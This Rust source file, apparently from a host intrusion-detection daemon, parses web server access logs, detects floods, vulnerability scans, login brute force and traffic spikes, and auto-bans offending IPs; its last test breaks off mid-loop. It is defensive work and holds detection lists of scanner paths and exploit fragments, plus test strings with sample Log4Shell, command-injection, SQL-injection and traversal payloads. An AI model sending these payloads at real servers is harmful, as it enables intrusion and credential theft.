//! HTTP (L7) attack detection from web server access logs.
//!
//! Every access log line in the common/combined format (the default for
//! nginx and Apache) is parsed for the client address, path and status.
//! Per address and per minute the detector counts requests, "404 Not Found"
//! responses and requests to paths only vulnerability scanners ask for; for
//! the whole server it counts 5xx errors and learns the usual request rate
//! to notice traffic spikes.
//!
//! Requests from trusted reverse proxies (Cloudflare and loopback by default)
//! are attributed to the client address found later in the log line
//! (`$http_x_forwarded_for`, `$http_cf_connecting_ip`). When the log has no
//! such address, those requests only feed the server-wide statistics: the
//! proxy itself is never blamed or banned.

use std::{
    collections::HashMap,
    net::IpAddr,
    sync::{Arc, Mutex, PoisonError},
    time::{Duration, Instant},
};

use stolasedr_core::{
    alert::{truncate_chars, Action, Alert, AlertKind, Severity},
    config::Http,
    i18n::Strings,
    net,
};
use tokio::task::JoinSet;
use tracing::{info, warn};

use crate::{daemon::Daemon, logtail::LogTail};

const NAME: &str = "http";
const MINUTE: Duration = Duration::from_secs(60);
/// How long an address stays quiet after an alert of the same kind.
const REALERT_AFTER: Duration = Duration::from_secs(600);
/// Re-check configuration and look for new log files this often.
const RESCAN_LOGS: Duration = Duration::from_secs(300);
/// Minutes of history before traffic spikes are judged.
const BASELINE_WARMUP_MINUTES: u32 = 15;
const SPIKE_MULTIPLIER: f64 = 5.0;
const SPIKE_FLOOR_PER_MIN: u64 = 1_200;
const MAX_TRACKED_IPS: usize = 50_000;
const MAX_SAMPLE_PATHS: usize = 5;

/// Paths that only vulnerability scanners and bots request on most sites.
const SCANNER_PATHS: &[&str] = &[
    "/.env",
    "/.git/",
    "/.aws/",
    "/.ssh/",
    "/.svn/",
    "/.ds_store",
    "/wp-config.php",
    "/phpmyadmin",
    "/pma/",
    "/myadmin",
    "/vendor/phpunit",
    "/cgi-bin/",
    "/actuator",
    "/server-status",
    "/boaform",
    "/hnap1",
    "/shell.php",
    "/config.json",
    "/.vscode/",
    "/backup.sql",
    "/dump.sql",
    "/etc/passwd",
    "/solr/admin",
    "/owa/auth",
    "/console/",
    "/.htpasswd",
    "/.htaccess",
    "/web.config",
    "/id_rsa",
    "/.bash_history",
    "/.docker",
    "/docker-compose.yml",
    "/.kube/",
    "/_ignition/",
    "/telescope/",
    "/druid/",
    "/manager/html",
    "/jenkins/script",
    "/setup.cgi",
    "/gponform",
    "/wp-admin/setup-config.php",
    "/wp-admin/install.php",
    "/adminer.php",
    "/sftp-config.json",
    "/.npmrc",
    "/.travis.yml",
    "/storage/logs/laravel.log",
    "/vendor/composer/installed.json",
    "/autodiscover/autodiscover.xml",
    "/ecp/",
    "/remote/fgt_lang",
    "/global-protect/",
    "/+cscoe+/",
    "/dana-na/",
];

/// Fragments of exploit payloads in a request URI: SQL injection, path
/// traversal, remote code execution, template injection, Log4Shell.
const ATTACK_PATTERNS: &[&str] = &[
    "../",
    "..%2f",
    "%2e%2e",
    "%252e%252e",
    "/etc/passwd",
    "/proc/self/",
    "union select",
    "union%20select",
    "union+select",
    "information_schema",
    "sleep(",
    "benchmark(",
    "' or '1'='1",
    "%27%20or%20",
    "<script",
    "%3cscript",
    "javascript:",
    "onerror=",
    "${jndi:",
    "%24%7bjndi",
    "php://",
    "data://",
    "expect://",
    "file://",
    "base64_decode(",
    "allow_url_include",
    "auto_prepend_file",
    "cmd=",
    "exec=",
    ";wget ",
    ";curl ",
    "|wget",
    "|curl",
    "%7cwget",
    "$(wget",
    "`wget",
    "/bin/sh",
    "/bin/bash",
    "{{7*7}}",
    "${7*7}",
    "%00",
    "eval-stdin.php",
    "invokefunction",
    "call_user_func_array",
];

/// Login endpoints whose POST requests count as login attempts.
const LOGIN_PATHS: &[&str] = &[
    "/wp-login.php",
    "/xmlrpc.php",
    "/administrator/index.php",
    "/administrator/",
    "/user/login",
    "/admin/login",
    "/login",
    "/signin",
    "/sign-in",
    "/auth/login",
    "/account/login",
    "/users/sign_in",
    "/phpmyadmin/index.php",
    "/index.php?route=account/login",
    "/admin",
    "/bitrix/admin/",
];

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    pub ip: IpAddr,
    pub path: String,
    pub status: u16,
    pub post: bool,
    /// Client address from forwarding headers, for JSON logs.
    pub forwarded: Option<IpAddr>,
}

/// Parses an access log line: JSON (Caddy, Traefik, custom `escape=json`
/// formats) or common/combined (nginx, Apache, LiteSpeed, Traefik).
pub fn parse_line(line: &str) -> Option<Entry> {
    let trimmed = line.trim_start();
    if trimmed.starts_with('{') {
        return parse_json(trimmed);
    }
    parse_combined(line)
}

/// `203.0.113.5 - - [21/Nov/2026:10:00:00 +0000] "GET /path HTTP/1.1" 200 512 ...`
fn parse_combined(line: &str) -> Option<Entry> {
    let ip = parse_ip(line.split_whitespace().next()?)?;
    let open = line.find('"')?;
    let rest = &line[open + 1..];
    let close = rest.find('"')?;
    let request = &rest[..close];
    let mut parts = request.split_whitespace();
    let method = parts.next().unwrap_or("");
    let path = clip(parts.next().unwrap_or(""));
    let status = rest[close + 1..].split_whitespace().next()?.parse().ok()?;
    Some(Entry {
        ip,
        path,
        status,
        post: method.eq_ignore_ascii_case("POST"),
        forwarded: None,
    })
}

/// Field names used by Caddy (`request.client_ip`, `request.uri`,
/// `status`), Traefik (`ClientHost`, `RequestPath`, `DownstreamStatus`) and
/// common hand-written nginx JSON formats.
fn parse_json(line: &str) -> Option<Entry> {
    let value: serde_json::Value = serde_json::from_str(line).ok()?;
    let request = value.get("request");
    let field = |names: &[&str]| -> Option<&serde_json::Value> {
        names.iter().find_map(|name| {
            value
                .get(*name)
                .or_else(|| request.and_then(|r| r.get(*name)))
                .filter(|v| !v.is_null())
        })
    };
    let text = |v: &serde_json::Value| v.as_str().map(str::to_owned);

    let ip = field(&[
        "client_ip",
        "remote_ip",
        "remote_addr",
        "ClientHost",
        "ClientAddr",
        "ip",
        "clientip",
        "client",
    ])
    .and_then(|v| v.as_str())
    .and_then(parse_ip)?;
    let status = field(&[
        "status",
        "DownstreamStatus",
        "status_code",
        "response_status",
    ])
    .and_then(|v| v.as_u64().or_else(|| v.as_str()?.parse().ok()))
    .and_then(|s| u16::try_from(s).ok())?;
    let mut method = field(&["method", "RequestMethod", "request_method"]).and_then(text);
    let path = match field(&["uri", "request_uri", "RequestPath", "path", "url"]).and_then(text) {
        Some(path) => path,
        // nginx `$request`: "GET /path HTTP/1.1".
        None => {
            let line = request.and_then(|r| r.as_str())?;
            let mut parts = line.split_whitespace();
            method = method.or_else(|| parts.next().map(str::to_owned));
            parts.next()?.to_owned()
        }
    };
    let forwarded = request
        .and_then(|r| r.get("headers"))
        .and_then(|headers| {
            ["Cf-Connecting-Ip", "X-Real-Ip", "X-Forwarded-For"]
                .iter()
                .find_map(|name| headers.get(*name))
        })
        .or_else(|| field(&["http_cf_connecting_ip", "http_x_forwarded_for"]))
        .and_then(|v| match v {
            serde_json::Value::Array(items) => items.first().and_then(|i| i.as_str()),
            other => other.as_str(),
        })
        .and_then(|s| s.split(',').next())
        .and_then(|s| parse_ip(s.trim()));
    Some(Entry {
        ip,
        path: clip(&path),
        status,
        post: method.is_some_and(|m| m.eq_ignore_ascii_case("POST")),
        forwarded,
    })
}

/// An address, possibly with a port (`203.0.113.5:4711`, `[2001:db8::1]:443`).
fn parse_ip(s: &str) -> Option<IpAddr> {
    if let Ok(ip) = s.parse() {
        return Some(ip);
    }
    if let Ok(addr) = s.parse::<std::net::SocketAddr>() {
        return Some(addr.ip());
    }
    None
}

fn clip(path: &str) -> String {
    path.chars().take(200).collect()
}

/// A request only a vulnerability scanner or an exploit sends.
fn is_scanner_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    SCANNER_PATHS.iter().any(|p| lower.starts_with(p))
        || ATTACK_PATTERNS.iter().any(|p| lower.contains(p))
}

fn is_login_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    let without_query = lower.split('?').next().unwrap_or("");
    LOGIN_PATHS.iter().any(|p| {
        if p.contains('?') {
            lower.starts_with(p)
        } else {
            without_query == *p || without_query.trim_end_matches('/') == p.trim_end_matches('/')
        }
    })
}

#[derive(Debug, Clone, PartialEq)]
pub enum Finding {
    Flood {
        ip: IpAddr,
        per_minute: u32,
    },
    NotFound {
        ip: IpAddr,
        per_minute: u32,
        paths: Vec<String>,
    },
    Scanner {
        ip: IpAddr,
        hits: u32,
        paths: Vec<String>,
    },
    LoginBrute {
        ip: IpAddr,
        attempts: u32,
        paths: Vec<String>,
    },
    Errors {
        per_minute: u64,
    },
    Spike {
        per_minute: u64,
        baseline: u64,
    },
}

#[derive(Debug)]
struct IpWindow {
    started: Instant,
    requests: u32,
    not_found: u32,
    scanner_hits: u32,
    logins: u32,
    paths: Vec<String>,
    login_paths: Vec<String>,
    alerted: [Option<Instant>; 4],
}

impl IpWindow {
    fn new(now: Instant) -> Self {
        Self {
            started: now,
            requests: 0,
            not_found: 0,
            scanner_hits: 0,
            logins: 0,
            paths: Vec::new(),
            login_paths: Vec::new(),
            alerted: [None; 4],
        }
    }

    fn may_alert(&mut self, slot: usize, now: Instant) -> bool {
        let ok = match self.alerted[slot] {
            Some(t) => now.duration_since(t) >= REALERT_AFTER,
            None => true,
        };
        if ok {
            self.alerted[slot] = Some(now);
        }
        ok
    }
}

/// Request statistics shared by all followed logs.
#[derive(Debug)]
pub struct Analyzer {
    ips: HashMap<IpAddr, IpWindow>,
    minute_started: Instant,
    minute_requests: u64,
    minute_errors: u64,
    baseline: f64,
    minutes_seen: u32,
    errors_alerted: Option<Instant>,
    spike_alerted: Option<Instant>,
}

impl Analyzer {
    pub fn new(now: Instant) -> Self {
        Self {
            ips: HashMap::new(),
            minute_started: now,
            minute_requests: 0,
            minute_errors: 0,
            baseline: 0.0,
            minutes_seen: 0,
            errors_alerted: None,
            spike_alerted: None,
        }
    }

    /// Counts a request for the server-wide statistics only (traffic spike,
    /// 5xx errors). Used alone when the client address is unknown: a proxy
    /// that does not log the original address must not be blamed itself.
    pub fn observe_global(&mut self, status: u16, now: Instant, cfg: &Http) -> Vec<Finding> {
        let mut findings = Vec::new();
        self.roll_minute(now, &mut findings);

        self.minute_requests += 1;
        if status >= 500 {
            self.minute_errors += 1;
            if self.minute_errors >= u64::from(cfg.errors_5xx_per_min)
                && cooled(&mut self.errors_alerted, now)
            {
                findings.push(Finding::Errors {
                    per_minute: self.minute_errors,
                });
            }
        }
        findings
    }

    pub fn observe(&mut self, entry: &Entry, now: Instant, cfg: &Http) -> Vec<Finding> {
        let mut findings = self.observe_global(entry.status, now, cfg);

        if self.ips.len() >= MAX_TRACKED_IPS && !self.ips.contains_key(&entry.ip) {
            self.ips
                .retain(|_, w| now.duration_since(w.started) < MINUTE * 2);
            if self.ips.len() >= MAX_TRACKED_IPS {
                self.ips.clear();
            }
        }
        let window = self
            .ips
            .entry(entry.ip)
            .or_insert_with(|| IpWindow::new(now));
        if now.duration_since(window.started) >= MINUTE {
            window.started = now;
            window.requests = 0;
            window.not_found = 0;
            window.scanner_hits = 0;
            window.logins = 0;
            window.paths.clear();
            window.login_paths.clear();
        }

        window.requests += 1;
        let scanner = is_scanner_path(&entry.path);
        if entry.status == 404 {
            window.not_found += 1;
        }
        if scanner {
            window.scanner_hits += 1;
        }
        if (scanner || entry.status == 404)
            && window.paths.len() < MAX_SAMPLE_PATHS
            && !window.paths.contains(&entry.path)
        {
            window.paths.push(entry.path.clone());
        }

        if entry.post && is_login_path(&entry.path) {
            window.logins += 1;
            let path = entry.path.split('?').next().unwrap_or("").to_owned();
            if window.login_paths.len() < MAX_SAMPLE_PATHS && !window.login_paths.contains(&path) {
                window.login_paths.push(path);
            }
            if window.logins >= cfg.login_attempts_per_ip_per_min && window.may_alert(3, now) {
                findings.push(Finding::LoginBrute {
                    ip: entry.ip,
                    attempts: window.logins,
                    paths: window.login_paths.clone(),
                });
            }
        }

        if window.requests >= cfg.requests_per_ip_per_min && window.may_alert(0, now) {
            findings.push(Finding::Flood {
                ip: entry.ip,
                per_minute: window.requests,
            });
        }
        if window.scanner_hits >= cfg.scanner_hits_per_ip_per_min && window.may_alert(1, now) {
            findings.push(Finding::Scanner {
                ip: entry.ip,
                hits: window.scanner_hits,
                paths: window.paths.clone(),
            });
        } else if window.not_found >= cfg.not_found_per_ip_per_min && window.may_alert(2, now) {
            findings.push(Finding::NotFound {
                ip: entry.ip,
                per_minute: window.not_found,
                paths: window.paths.clone(),
            });
        }
        findings
    }

    /// Closes the current minute: judges the traffic spike and updates the
    /// learned baseline.
    fn roll_minute(&mut self, now: Instant, findings: &mut Vec<Finding>) {
        if now.duration_since(self.minute_started) < MINUTE {
            return;
        }
        let total = self.minute_requests;
        let threshold = (self.baseline * SPIKE_MULTIPLIER).max(SPIKE_FLOOR_PER_MIN as f64);
        let spike = self.minutes_seen >= BASELINE_WARMUP_MINUTES && total as f64 > threshold;
        if spike {
            if cooled(&mut self.spike_alerted, now) {
                findings.push(Finding::Spike {
                    per_minute: total,
                    baseline: self.baseline.round() as u64,
                });
            }
        } else {
            self.baseline = if self.minutes_seen == 0 {
                total as f64
            } else {
                self.baseline * 0.9 + total as f64 * 0.1
            };
            self.minutes_seen = self.minutes_seen.saturating_add(1);
        }
        self.minute_started = now;
        self.minute_requests = 0;
        self.minute_errors = 0;
        self.ips.retain(|_, w| {
            now.duration_since(w.started) < MINUTE * 2
                || w.alerted
                    .iter()
                    .flatten()
                    .any(|t| now.duration_since(*t) < REALERT_AFTER)
        });
    }
}

fn cooled(last: &mut Option<Instant>, now: Instant) -> bool {
    let ok = match last {
        Some(t) => now.duration_since(*t) >= REALERT_AFTER,
        None => true,
    };
    if ok {
        *last = Some(now);
    }
    ok
}

pub async fn run(daemon: Arc<Daemon>) {
    let analyzer = Arc::new(Mutex::new(Analyzer::new(Instant::now())));
    loop {
        let config = daemon.config();
        if !config.http.enabled {
            daemon.report_health(NAME, false, "disabled");
            tokio::time::sleep(Duration::from_secs(60)).await;
            continue;
        }
        let configured = config.http.access_logs.clone();
        let discover = config.http.auto_discover;
        let logs = tokio::task::spawn_blocking(move || collect_logs(&configured, discover))
            .await
            .unwrap_or_default();
        if logs.is_empty() {
            daemon.report_health(NAME, true, "no access logs found");
            tokio::time::sleep(RESCAN_LOGS).await;
            continue;
        }

        let shown = if logs.len() > 3 {
            format!("{} and {} more", logs[..3].join(", "), logs.len() - 3)
        } else {
            logs.join(", ")
        };
        daemon.report_health(NAME, true, format!("following {shown}"));
        let mut tasks = JoinSet::new();
        for log in logs {
            tasks.spawn(follow(Arc::clone(&daemon), log, Arc::clone(&analyzer)));
        }
        tokio::time::sleep(RESCAN_LOGS).await;
        tasks.abort_all();
    }
}

/// Directories where web servers and panels (Hestia, ISPmanager, Virtualmin)
/// keep access logs, one per site.
const LOG_DIRS: &[&str] = &[
    "/var/log/nginx",
    "/var/log/nginx/domains",
    "/var/log/apache2",
    "/var/log/apache2/domains",
    "/var/log/httpd",
    "/var/log/httpd/domains",
    "/var/log/caddy",
    "/var/log/traefik",
    "/var/log/litespeed",
    "/usr/local/lsws/logs",
    "/var/www/httpd-logs",
    "/var/log/virtualmin",
];
/// Logs followed at once; each one is an open file and a task.
const MAX_LOGS: usize = 64;
/// Logs not written for this long belong to dead sites and are skipped.
const STALE_LOG: Duration = Duration::from_secs(7 * 24 * 3600);

/// Configured logs that exist, plus discovered ones, without duplicates.
fn collect_logs(configured: &[String], discover: bool) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    let mut logs = Vec::new();
    let mut push = |path: std::path::PathBuf| {
        let real = std::fs::canonicalize(&path).unwrap_or_else(|_| path.clone());
        if logs.len() < MAX_LOGS && seen.insert(real) {
            logs.push(path.display().to_string());
        }
    };
    for path in configured {
        let path = std::path::PathBuf::from(path);
        if path.is_file() {
            push(path);
        }
    }
    if discover {
        for dir in LOG_DIRS {
            let Ok(entries) = std::fs::read_dir(dir) else {
                continue;
            };
            let mut found: Vec<std::path::PathBuf> = entries
                .filter_map(Result::ok)
                .filter(|e| {
                    let name = e.file_name().to_string_lossy().to_ascii_lowercase();
                    is_access_log_name(&name, dir)
                        && e.metadata().is_ok_and(|m| {
                            m.is_file()
                                && m.modified()
                                    .ok()
                                    .and_then(|t| t.elapsed().ok())
                                    .is_some_and(|age| age < STALE_LOG)
                        })
                })
                .map(|e| e.path())
                .collect();
            found.sort();
            found.into_iter().for_each(&mut push);
        }
    }
    logs
}

/// Current access logs, not rotated copies or error logs.
fn is_access_log_name(name: &str, dir: &str) -> bool {
    const ARCHIVES: &[&str] = &[".gz", ".xz", ".bz2", ".zst", ".zip", ".old", ".bak"];
    if ARCHIVES.iter().any(|ext| name.ends_with(ext)) || name.contains("error") {
        return false;
    }
    // Rotated: access.log.1, access.log-20261201
    let last = name.rsplit(['.', '-', '_']).next().unwrap_or("");
    if !last.is_empty() && last.chars().all(|c| c.is_ascii_digit()) {
        return false;
    }
    if name.contains("access") {
        return true;
    }
    // Directories holding only access logs: Caddy, Traefik, panel per-domain
    // logs (example.com.log).
    let only_access =
        dir.ends_with("caddy") || dir.ends_with("traefik") || dir.ends_with("domains");
    only_access && name.ends_with(".log")
}

async fn follow(daemon: Arc<Daemon>, log: String, analyzer: Arc<Mutex<Analyzer>>) {
    let mut tail = match LogTail::open(&log).await {
        Ok(tail) => tail,
        Err(e) => {
            warn!("cannot follow {log}: {e:#}");
            return;
        }
    };
    info!(log = %log, "following access log");
    let mut proxied_without_client: u64 = 0;
    let mut warned_no_client_ip = false;
    loop {
        let lines = match tail.next_lines().await {
            Ok(lines) => lines,
            Err(e) => {
                warn!("reading {} failed: {e:#}", tail.path().display());
                return;
            }
        };
        let config = daemon.config();
        let allow = daemon.allowlist();
        let (proxies, _) = net::parse_list(&config.http.trusted_proxies);
        let mut findings = Vec::new();
        {
            let mut analyzer = analyzer.lock().unwrap_or_else(PoisonError::into_inner);
            let now = Instant::now();
            for line in &lines {
                let Some(mut entry) = parse_line(line) else {
                    continue;
                };
                if net::contains_any(&proxies, &entry.ip) {
                    let from_header = entry
                        .forwarded
                        .filter(|ip| !net::contains_any(&proxies, ip));
                    let client = match from_header {
                        Some(ip) => Some(ip),
                        None if entry.forwarded.is_none() => forwarded_client(line, &proxies),
                        None => None,
                    };
                    match client {
                        Some(client) => entry.ip = client,
                        None => {
                            // Behind a proxy that does not log the client
                            // address: count the request, blame nobody.
                            proxied_without_client += 1;
                            findings.extend(analyzer.observe_global(
                                entry.status,
                                now,
                                &config.http,
                            ));
                            continue;
                        }
                    }
                }
                if allow.allows_ip(&entry.ip) {
                    continue;
                }
                daemon.stats().http_request(entry.ip);
                findings.extend(analyzer.observe(&entry, now, &config.http));
            }
        }
        if proxied_without_client > 0 && !warned_no_client_ip {
            warned_no_client_ip = true;
            warn!(
                log = %log,
                "requests arrive through a reverse proxy (e.g. Cloudflare) but the log has no client address; \
                 per-address detection needs $http_cf_connecting_ip or $http_x_forwarded_for in the log format"
            );
            daemon.report_health(
                NAME,
                true,
                format!("{log}: proxy without client IP in log, per-address detection limited"),
            );
        }
        let strings = config.general.language.strings();
        for finding in findings {
            let alert = build_alert(&finding, &log, strings);
            let alert = match &finding {
                Finding::Flood { ip, .. }
                | Finding::Scanner { ip, .. }
                | Finding::LoginBrute { ip, .. } => {
                    let reason = match finding {
                        Finding::Flood { .. } => "http flood",
                        Finding::Scanner { .. } => "vulnerability scan",
                        _ => "web login brute force",
                    };
                    let outcome = daemon
                        .auto_ban(*ip, reason, "http")
                        .map(|r| r.map(|minutes| format!("{minutes} {}", strings.unit_minutes)));
                    crate::protect::apply_outcome(
                        alert,
                        outcome,
                        Action::IpBlocked,
                        strings.label_ban_duration,
                        strings,
                    )
                }
                _ => alert,
            };
            daemon.alert(&alert).await;
        }
    }
}

/// Finds the original client address in a log line written behind a proxy:
/// the first address after the request that is not itself a trusted proxy.
/// This covers `$http_x_forwarded_for` and `$http_cf_connecting_ip` appended
/// to the log format, quoted or not.
pub fn forwarded_client(line: &str, proxies: &[net::Cidr]) -> Option<IpAddr> {
    let open = line.find('"')?;
    let after_request = line[open + 1..].find('"').map(|i| open + 1 + i + 1)?;
    line[after_request..]
        .split(|c: char| c.is_whitespace() || c == '"' || c == ',')
        .filter(|token| !token.is_empty())
        .filter_map(|token| token.parse::<IpAddr>().ok())
        .find(|ip| !net::contains_any(proxies, ip) && !ip.is_unspecified())
}

fn build_alert(finding: &Finding, log: &str, s: &Strings) -> Alert {
    let alert = match finding {
        Finding::Flood { ip, per_minute } => {
            Alert::new(AlertKind::HttpFlood, Severity::Warning, s.title_http_flood)
                .with_body(s.body_http_flood)
                .with_field(s.label_source_ip, ip.to_string())
                .with_field(s.label_requests_per_min, per_minute.to_string())
                .with_dedup_key(format!("http-flood:{ip}"))
        }
        Finding::Scanner { ip, hits, paths } => Alert::new(
            AlertKind::HttpScanner,
            Severity::Warning,
            s.title_http_scanner,
        )
        .with_field(s.label_source_ip, ip.to_string())
        .with_field(s.label_requests_per_min, hits.to_string())
        .with_field(s.label_paths, sample_paths(paths))
        .with_dedup_key(format!("http-scanner:{ip}")),
        Finding::NotFound {
            ip,
            per_minute,
            paths,
        } => Alert::new(
            AlertKind::HttpScanner,
            Severity::Info,
            s.title_http_not_found,
        )
        .with_field(s.label_source_ip, ip.to_string())
        .with_field(s.label_requests_per_min, per_minute.to_string())
        .with_field(s.label_paths, sample_paths(paths))
        .with_dedup_key(format!("http-404:{ip}")),
        Finding::LoginBrute {
            ip,
            attempts,
            paths,
        } => Alert::new(
            AlertKind::HttpBruteForce,
            Severity::Warning,
            s.title_http_brute_force,
        )
        .with_body(s.body_http_brute_force)
        .with_field(s.label_source_ip, ip.to_string())
        .with_field(s.label_requests_per_min, attempts.to_string())
        .with_field(s.label_paths, sample_paths(paths))
        .with_dedup_key(format!("http-brute:{ip}")),
        Finding::Errors { per_minute } => Alert::new(
            AlertKind::HttpErrors,
            Severity::Warning,
            s.title_http_errors,
        )
        .with_field(s.label_requests_per_min, per_minute.to_string())
        .with_dedup_key("http-5xx"),
        Finding::Spike {
            per_minute,
            baseline,
        } => Alert::new(AlertKind::HttpSpike, Severity::Warning, s.title_http_spike)
            .with_body(s.body_http_flood)
            .with_field(s.label_requests_per_min, per_minute.to_string())
            .with_field(s.label_baseline, baseline.to_string())
            .with_dedup_key("http-spike"),
    };
    alert
        .with_field(s.label_log, log)
        .with_action(Action::AlertOnly)
}

fn sample_paths(paths: &[String]) -> String {
    paths
        .iter()
        .map(|p| truncate_chars(p, 80))
        .collect::<Vec<_>>()
        .join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every field of an access log line is chosen by the client.
    #[test]
    fn parsers_survive_mutated_input() {
        let seeds = [
            r#"203.0.113.5 - - [07/Dec/2026:10:00:00 +0000] "GET /wp-login.php?a=1 HTTP/1.1" 200 512 "-" "Mozilla/5.0" "198.51.100.2""#,
            r#"2001:db8::1 - user [07/Dec/2026:10:00:00 +0000] "POST /index.php HTTP/2.0" 404 0 "https://x/" "curl/8""#,
            r#"{"remote_addr":"203.0.113.5","request":"GET /.env HTTP/1.1","status":404,"http_user_agent":"x","time_local":"07/Dec/2026:10:00:00 +0000"}"#,
            r#"{"request":{"remote_ip":"203.0.113.5","method":"GET","uri":"/admin"},"status":401,"ts":1765101600.5}"#,
        ];
        let (proxies, _) = net::parse_list(&["127.0.0.1".to_owned(), "10.0.0.0/8".to_owned()]);
        for line in stolasedr_core::testkit::mutations(&seeds, 30_000) {
            if let Some(entry) = parse_line(&line) {
                let _ = is_scanner_path(&entry.path);
                let _ = is_login_path(&entry.path);
                let _ = clip(&entry.path);
            }
            let _ = forwarded_client(&line, &proxies);
            let _ = is_scanner_path(&line);
            let _ = clip(&line);
        }
    }

    fn entry(ip: &str, path: &str, status: u16) -> Entry {
        Entry {
            ip: ip.parse().unwrap(),
            path: path.into(),
            status,
            post: false,
            forwarded: None,
        }
    }

    fn post(ip: &str, path: &str, status: u16) -> Entry {
        Entry {
            post: true,
            ..entry(ip, path, status)
        }
    }

    #[test]
    fn parses_combined_log_lines() {
        let line = r#"203.0.113.5 - - [21/Nov/2026:10:00:00 +0000] "GET /wp-login.php?x=1 HTTP/1.1" 404 512 "-" "curl/8.0""#;
        assert_eq!(
            parse_line(line),
            Some(entry("203.0.113.5", "/wp-login.php?x=1", 404))
        );
        let v6 = r#"2001:db8::7 - user [21/Nov/2026:10:00:00 +0000] "POST /api HTTP/2.0" 502 0"#;
        assert_eq!(parse_line(v6), Some(post("2001:db8::7", "/api", 502)));
        assert_eq!(parse_line("garbage"), None);
    }

    #[test]
    fn detects_flood_once_per_window() {
        let cfg = Http {
            requests_per_ip_per_min: 50,
            ..Http::default()
        };
        let mut analyzer = Analyzer::new(Instant::now());
        let now = Instant::now();
        let mut floods = 0;
        for _ in 0..200 {
            floods += analyzer
                .observe(&entry("198.51.100.9", "/", 200), now, &cfg)
                .iter()
                .filter(|f| matches!(f, Finding::Flood { .. }))
                .count();
        }
        assert_eq!(floods, 1);
    }

    #[test]
    fn detects_scanners_but_not_normal_browsing() {
        let cfg = Http {
            scanner_hits_per_ip_per_min: 3,
            ..Http::default()
        };
        let mut analyzer = Analyzer::new(Instant::now());
        let now = Instant::now();
        let mut found = Vec::new();
        for path in ["/.env", "/.git/config", "/phpmyadmin/index.php"] {
            found.extend(analyzer.observe(&entry("192.0.2.1", path, 404), now, &cfg));
        }
        assert!(matches!(&found[..], [Finding::Scanner { hits: 3, .. }]));

        for path in ["/", "/about", "/contact", "/blog/post-1"] {
            assert!(analyzer
                .observe(&entry("192.0.2.2", path, 200), now, &cfg)
                .is_empty());
        }
    }

    #[test]
    fn finds_client_behind_proxies() {
        let (proxies, _) = net::parse_list(&net::default_trusted_proxies());
        let cf = r#"104.22.56.165 - - [21/Nov/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 1 "-" "curl" "198.51.100.23""#;
        assert_eq!(
            forwarded_client(cf, &proxies),
            Some("198.51.100.23".parse().unwrap())
        );
        let xff = r#"127.0.0.1 - - [21/Nov/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "ua" "203.0.113.9, 172.68.151.67""#;
        assert_eq!(
            forwarded_client(xff, &proxies),
            Some("203.0.113.9".parse().unwrap())
        );
        let bare = r#"172.68.151.67 - - [21/Nov/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "http://10.0.0.1/" "ua""#;
        assert_eq!(forwarded_client(bare, &proxies), None);
    }
    #[test]
    fn parses_json_logs() {
        let caddy = r#"{"level":"info","logger":"http.log.access","request":{"remote_ip":"172.68.1.1","client_ip":"198.51.100.4","method":"POST","uri":"/wp-login.php","headers":{"Cf-Connecting-Ip":["198.51.100.4"]}},"status":200}"#;
        let e = parse_line(caddy).unwrap();
        assert_eq!(e.ip, "198.51.100.4".parse::<IpAddr>().unwrap());
        assert_eq!(e.path, "/wp-login.php");
        assert!(e.post);
        assert_eq!(e.forwarded, Some("198.51.100.4".parse().unwrap()));

        let traefik = r#"{"ClientHost":"203.0.113.7","RequestMethod":"GET","RequestPath":"/.env","DownstreamStatus":404}"#;
        assert_eq!(
            parse_line(traefik),
            Some(entry("203.0.113.7", "/.env", 404))
        );

        let nginx =
            r#"{"remote_addr":"192.0.2.9:51234","request":"GET /x HTTP/1.1","status":"502"}"#;
        assert_eq!(parse_line(nginx), Some(entry("192.0.2.9", "/x", 502)));
        assert_eq!(parse_line("{not json"), None);
    }

    #[test]
    fn recognises_exploit_payloads() {
        for path in [
            "/index.php?id=1%20union%20select%201,2",
            "/?x=${jndi:ldap://203.0.113.1/a}",
            "/page.php?file=php://filter/convert.base64-encode/resource=index",
            "/cgi?cmd=;wget http://x/y",
            "/download?f=..%2f..%2fetc%2fpasswd",
        ] {
            assert!(is_scanner_path(path), "{path}");
        }
        for path in [
            "/",
            "/blog/union-station",
            "/scripts/app.js",
            "/search?q=select+shoes",
        ] {
            assert!(!is_scanner_path(path), "{path}");
        }
    }

    #[test]
    fn detects_login_brute_force_only_on_posts() {
        let cfg = Http {
            login_attempts_per_ip_per_min: 5,
            ..Http::default()
        };
        let mut analyzer = Analyzer::new(Instant::now());
        let now = Instant::now();
        for _ in 0..10 {
            assert!(analyzer
                .observe(&entry("192.0.2.5", "/wp-login.php", 200), now, &cfg)
                .iter()
                .all(|f| !matches!(f, Finding::LoginBrute { .. })));
        }
        let mut found = 0;
        for _ in 0..10 {
            found += analyzer
                .observe(&post("192.0.2.6", "/xmlrpc.php", 200), now, &cfg)
                .iter()
                .filter(|f| matches!(f, Finding::LoginBrute { attempts: 5, .. }))
                .count();
        }
        assert_eq!(found, 1);
    }

    #[test]
    fn picks_current_access_logs_only() {
        assert!(is_access_log_name("access.log", "/var/log/nginx"));
        assert!(is_access_log_name(
            "shop.example.com.access.log",
            "/var/log/nginx"
        ));
        assert!(is_access_log_name("ssl_access_log", "/var/log/httpd"));
        assert!(is_access_log_name(
            "example.com.log",
            "/var/log/apache2/domains"
        ));
        assert!(!is_access_log_name("access.log.1", "/var/log/nginx"));
        assert!(!is_access_log_name("access.log.2.gz", "/var/log/nginx"));
        assert!(!is_access_log_name("access.log-20261201", "/var/log/nginx"));
        assert!(!is_access_log_name("error.log", "/var/log/nginx"));
        assert!(!is_access_log_name(
            "example.com.error.log",
            "/var/log/apache2/domains"
        ));
        assert!(!is_access_log_name(
            "example.com.bytes",
            "/var/log/apache2/domains"
        ));
        assert!(!is_access_log_name("other.log", "/var/log/nginx"));
    }

    #[test]
    fn learns_baseline_and_flags_spikes() {
        let cfg = Http::default();
        let start = Instant::now();
        let mut analyzer = Analyzer::new(start);
        let mut spikes = 0;
        // 20 quiet minutes of 100 requests from many addresses, then a spike.
        for minute in 0..22u32 {
            let requests = if minute == 21 { 5_000 } else { 100 };
